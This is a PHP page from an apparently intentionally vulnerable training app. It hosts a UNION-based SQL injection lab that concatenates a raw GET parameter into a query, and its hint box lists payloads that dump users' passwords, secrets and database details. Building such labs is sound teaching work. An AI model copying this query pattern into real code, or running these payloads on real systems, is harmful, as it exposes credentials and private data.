<?php
session_start();
if (!isset($_SESSION['user_id'])) { header('Location: /vulnapp/login.php'); exit; }
require_once '../includes/db.php';
$page_title = 'SQL Injection UNION';
include '../includes/header.php';
$result=[]; $query=''; $error='';
if(isset($_GET['cat'])){
    $cat=$_GET['cat'];
    $query="SELECT id,name,price,category FROM products WHERE category='$cat'";
    $res=mysqli_query($conn,$query);
    if($res){ while($r=mysqli_fetch_assoc($res)) $result[]=$r; } else $error=mysqli_error($conn);
    siem_log($conn,'WARN','SQLI_UNION',"UNION SQLi: cat=$cat",$query);
}
?>
<div class="container">
<div class="page-title">💉 SQL Injection — UNION Based</div>
<div class="page-desc">ID: sqli-05 | CRITICAL — Use UNION to extract data from other tables</div>
<div class="grid-2">
<div class="card">
  <div class="card-title">🛒 Product Categories</div>
  <form method="GET">
    <div class="form-group"><label>Category</label><input type="text" name="cat" value="<?php echo htmlspecialchars($_GET['cat']??'Electronics'); ?>"></div>
    <button type="submit" class="btn btn-danger">Filter</button>
  </form>
  <?php if($query): ?><div class="terminal" style="margin-top:10px;"><span style="color:#f85149;">SQL:</span> <?php echo htmlspecialchars($query); ?><?php if($error): ?><br><span style="color:#f85149;">Error: <?php echo htmlspecialchars($error); ?></span><?php endif; ?></div><?php endif; ?>
  <?php if(count($result)>0): ?><table style="margin-top:10px;"><thead><tr><th>ID</th><th>Name</th><th>Price</th><th>Category</th></tr></thead><tbody><?php foreach($result as $r): ?><tr><td><?php echo htmlspecialchars($r['id']??''); ?></td><td><?php echo htmlspecialchars($r['name']??''); ?></td><td><?php echo htmlspecialchars($r['price']??''); ?></td><td><?php echo htmlspecialchars($r['category']??''); ?></td></tr><?php endforeach; ?></tbody></table><?php endif; ?>
</div>
<div class="card">
  <div class="card-title">💡 UNION Payloads</div>
  <div class="hint-box hint-danger"><div class="hint-title">⚡ Step by Step</div>
  1. Find columns: <code>Electronics' ORDER BY 4-- -</code><br>
  2. Test nulls: <code>x' UNION SELECT NULL,NULL,NULL,NULL-- -</code><br>
  3. Dump users: <code>x' UNION SELECT id,username,password,role FROM users-- -</code><br>
  4. Get secrets: <code>x' UNION SELECT id,username,secret,email FROM users-- -</code><br>
  5. DB info: <code>x' UNION SELECT 1,database(),version(),user()-- -</code>
  </div>
</div>
</div>
</div>
<?php include '../includes/footer.php'; ?>
